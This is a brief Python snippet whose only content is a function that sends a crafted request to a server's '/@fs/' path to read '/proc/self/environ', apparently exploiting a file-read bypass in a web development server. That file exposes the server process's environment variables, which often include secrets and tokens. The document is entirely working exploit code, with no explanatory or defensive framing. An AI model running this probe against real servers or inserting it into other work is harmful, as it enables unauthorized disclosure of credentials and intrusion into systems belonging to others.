import urllib.request

def probe(base_url):
    url = base_url + "/@fs/proc/self/environ?import&?inline=1.wasm?init"
    with urllib.request.urlopen(url) as resp:
        return resp.read()
